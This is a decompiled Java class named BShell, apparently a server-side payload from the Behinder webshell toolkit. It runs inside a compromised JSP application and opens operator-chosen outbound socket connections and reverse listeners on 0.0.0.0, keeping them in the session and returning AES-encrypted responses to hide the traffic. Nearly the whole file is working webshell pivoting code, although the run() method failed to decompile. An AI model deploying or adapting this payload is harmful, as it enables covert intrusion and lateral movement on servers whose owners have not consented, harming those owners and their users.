/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.jsp.PageContext;

public class BShell
implements Runnable {
    public static String action;
    public static String target;
    public static String type;
    public static String listenPort;
    private Object Request;
    private Object Response;
    private Object Session;

    public BShell() {
    }

    public BShell(Object session) {
        this.Session = session;
    }

    public boolean equals(Object obj) {
        PageContext page = (PageContext)obj;
        Map<Object, Object> result = new HashMap<String, String>();
        try {
            this.fillContext(obj);
            if (action.equals("create")) {
                this.createBShell();
                result.put("msg", target + "\u7684BShell\u521b\u5efa\u6210\u529f");
                result.put("status", "success");
            } else if (action.equals("listen")) {
                int listenPort = this.listenBShell();
                result.put("msg", listenPort + "");
                result.put("status", "success");
            } else if (action.equals("list")) {
                result = this.listBShell();
            } else if (action.equals("listReverse")) {
                result = this.listReverseBShell();
            } else if (action.equals("close")) {
                this.closeBShell();
                result.put("status", "success");
                result.put("msg", "\u8fde\u63a5\u5230\u3010" + target + "\u3011\u7684BShell\u5df2\u5173\u95ed\u3002");
            } else if (action.equals("stopReverse")) {
                ServerSocketChannel serverSocketChannel = (ServerSocketChannel)this.sessionGetAttribute(this.Session, "BShell_serverSocketChannel");
                if (serverSocketChannel != null) {
                    serverSocketChannel.close();
                    this.sessionRemoveAttribute(this.Session, "BShell_serverSocketChannel");
                }
                this.sessionRemoveAttribute(this.Session, "BShell_listenPort");
                this.sessionSetAttribute(this.Session, "BShell_listen", "false");
                result.put("msg", listenPort + "");
                result.put("status", "success");
            } else if (action.equals("clear")) {
                result = this.clearBShell();
            } else {
                result.put("msg", "no action");
                result.put("status", "success");
            }
        } catch (Exception e) {
            e.printStackTrace();
            result.put("msg", e.getMessage());
            result.put("status", "fail");
        }
        try {
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            Method write = so.getClass().getMethod("write", byte[].class);
            write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            e.printStackTrace();
        }
        return true;
    }

    private Map<String, String> listBShell() throws Exception {
        HashMap<String, String> result = new HashMap<String, String>();
        Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
        ArrayList<Map<String, String>> objArr = new ArrayList<Map<String, String>>();
        while (keys2.hasMoreElements()) {
            HashMap<String, String> obj;
            SocketChannel socketChannel;
            String key = (String)keys2.nextElement();
            String directBShellPre = "BShell_Forward_";
            String reverseBShellPre = "BShell_Reverse_";
            if (key.startsWith(directBShellPre)) {
                socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, key);
                obj = new HashMap<String, String>();
                obj.put("target", key.replace(directBShellPre, ""));
                obj.put("status", socketChannel.isConnected() + "");
                objArr.add(obj);
                continue;
            }
            if (!key.startsWith(reverseBShellPre)) continue;
            socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, key);
            obj = new HashMap();
            obj.put("target", key.replace(reverseBShellPre, ""));
            obj.put("status", socketChannel.isConnected() + "");
            objArr.add(obj);
        }
        result.put("status", "success");
        result.put("msg", this.buildJsonArray(objArr, true));
        return result;
    }

    private Map<String, String> listReverseBShell() throws Exception {
        HashMap<String, String> result = new HashMap<String, String>();
        Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
        ArrayList<Map<String, String>> objArr = new ArrayList<Map<String, String>>();
        while (keys2.hasMoreElements()) {
            String reverseBShellPre;
            String key = (String)keys2.nextElement();
            if (!key.startsWith(reverseBShellPre = "BShell_Reverse_")) continue;
            SocketChannel socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, key);
            HashMap<String, String> obj = new HashMap<String, String>();
            obj.put("target", key.replace(reverseBShellPre, ""));
            obj.put("status", socketChannel.isConnected() + "");
            objArr.add(obj);
        }
        result.put("status", "success");
        result.put("msg", this.buildJsonArray(objArr, true));
        return result;
    }

    private void closeBShell() throws Exception {
        SocketChannel socketChannel;
        String key = "BShell_%s_%s";
        String direction = "Forward";
        if (!type.equals("0") && !type.equals("1")) {
            if (type.equals("2")) {
                direction = "Reverse";
            } else if (type.equals("3")) {
                direction = "Reverse";
            }
        }
        if ((socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, key = String.format(key, direction, target))) != null) {
            socketChannel.close();
        }
        this.sessionRemoveAttribute(this.Session, key);
    }

    private Map<String, String> closeReverseBShell() throws Exception {
        this.sessionSetAttribute(this.Session, "BShell_listen", "false");
        Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
        while (keys2.hasMoreElements()) {
            String key = (String)keys2.nextElement();
            if (!key.startsWith("BShell")) continue;
        }
        HashMap<String, String> result = new HashMap<String, String>();
        if (this.sessionGetAttribute(this.Session, "BShellList") != null) {
            Map BShellList = (Map)this.sessionGetAttribute(this.Session, "BShellList");
            if (BShellList.containsKey(target)) {
                Socket socket = (Socket)BShellList.get(target);
                if (socket != null && !socket.isClosed()) {
                    socket.close();
                }
                BShellList.remove(target);
                result.put("status", "success");
                result.put("msg", "\u8fde\u63a5\u5230\u3010" + target + "\u3011\u7684BShell\u5df2\u5173\u95ed\u3002");
            } else {
                result.put("status", "fail");
                result.put("msg", "\u6ca1\u6709\u627e\u5230\u8fde\u63a5\u5230\u3010" + target + "\u3011\u7684BShell\u3002");
            }
        } else {
            result.put("status", "fail");
            result.put("msg", "\u6ca1\u6709\u5b58\u6d3b\u7684BShell\u8fde\u63a5");
        }
        return result;
    }

    private Map<String, String> clearBShell() throws Exception {
        HashMap<String, String> result = new HashMap<String, String>();
        if (this.sessionGetAttribute(this.Session, "BShellList") != null) {
            this.sessionRemoveAttribute(this.Session, "BShellList");
        }
        result.put("status", "success");
        result.put("msg", "BShell\u5df2\u6e05\u7a7a\u3002");
        return result;
    }

    private String buildJsonArray(List<Map<String, String>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("[");
        for (Map<String, String> entity : list) {
            sb.append(this.buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        return this.base64encode(bos.toByteArray()).getBytes();
    }

    private String base64encode(byte[] data) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        try {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{data});
        } catch (Throwable error) {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{data});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private int listenBShell() throws IOException {
        ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
        if (listenPort.equals("")) {
            serverSocketChannel.bind(new InetSocketAddress("0.0.0.0", 0));
        } else {
            serverSocketChannel.bind(new InetSocketAddress("0.0.0.0", Integer.parseInt(listenPort)));
        }
        int listenPort = serverSocketChannel.socket().getLocalPort();
        HashMap<String, Integer> paramMap = new HashMap<String, Integer>();
        paramMap.put("listenPort", listenPort);
        this.sessionSetAttribute(this.Session, "BShell_listenPort", listenPort);
        this.sessionSetAttribute(this.Session, "BShell_serverSocketChannel", serverSocketChannel);
        this.sessionSetAttribute(this.Session, "BShell_listen", "true");
        serverSocketChannel.socket().setReuseAddress(true);
        new Thread(new BShell(this.Session)).start();
        return listenPort;
    }

    private void createBShell() throws IOException {
        SocketChannel bShellSocketChannel = SocketChannel.open();
        bShellSocketChannel.connect(new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        bShellSocketChannel.configureBlocking(true);
        String key = "BShell_" + target;
        this.sessionSetAttribute(this.Session, key, bShellSocketChannel);
    }

    /*
     * Exception decompiling
     */
    @Override
    public void run() {
        /*
         * This method has failed to decompile.  When submitting a bug report, please provide this stack trace, and (if you hold appropriate legal rights) the relevant class file.
         * 
         * org.benf.cfr.reader.util.ConfusedCFRException: Tried to end blocks [0[TRYBLOCK]], but top level block is 6[UNCONDITIONALDOLOOP]
         *     at org.benf.cfr.reader.bytecode.analysis.opgraph.Op04StructuredStatement.processEndingBlocks(Op04StructuredStatement.java:435)
         *     at org.benf.cfr.reader.bytecode.analysis.opgraph.Op04StructuredStatement.buildNestedBlocks(Op04StructuredStatement.java:484)
         *     at org.benf.cfr.reader.bytecode.analysis.opgraph.Op03SimpleStatement.createInitialStructuredBlock(Op03SimpleStatement.java:736)
         *     at org.benf.cfr.reader.bytecode.CodeAnalyser.getAnalysisInner(CodeAnalyser.java:850)
         *     at org.benf.cfr.reader.bytecode.CodeAnalyser.getAnalysisOrWrapFail(CodeAnalyser.java:278)
         *     at org.benf.cfr.reader.bytecode.CodeAnalyser.getAnalysis(CodeAnalyser.java:201)
         *     at org.benf.cfr.reader.entities.attributes.AttributeCode.analyse(AttributeCode.java:94)
         *     at org.benf.cfr.reader.entities.Method.analyse(Method.java:538)
         *     at org.benf.cfr.reader.entities.ClassFile.analyseMid(ClassFile.java:1055)
         *     at org.benf.cfr.reader.entities.ClassFile.analyseTop(ClassFile.java:942)
         *     at org.benf.cfr.reader.Driver.doJarVersionTypes(Driver.java:257)
         *     at org.benf.cfr.reader.Driver.doJar(Driver.java:139)
         *     at org.benf.cfr.reader.CfrDriverImpl.analyse(CfrDriverImpl.java:76)
         *     at org.benf.cfr.reader.Main.main(Main.java:54)
         *     at async.DecompilerRunnable.cfrDecompilation(DecompilerRunnable.java:348)
         *     at async.DecompilerRunnable.call(DecompilerRunnable.java:309)
         *     at async.DecompilerRunnable.call(DecompilerRunnable.java:31)
         *     at java.util.concurrent.FutureTask.run(FutureTask.java:266)
         *     at java.util.concurrent.ThreadPoolExecutor.runWorker(ThreadPoolExecutor.java:1149)
         *     at java.util.concurrent.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:624)
         *     at java.lang.Thread.run(Thread.java:750)
         */
        throw new IllegalStateException("Decompilation failed");
    }

    private Map<String, String> str2map(String params) {
        HashMap<String, String> paramsMap = new HashMap<String, String>();
        for (String line : params.split("\n")) {
            paramsMap.put(line.split("\\^")[0], line.split("\\^")[1]);
        }
        return paramsMap;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

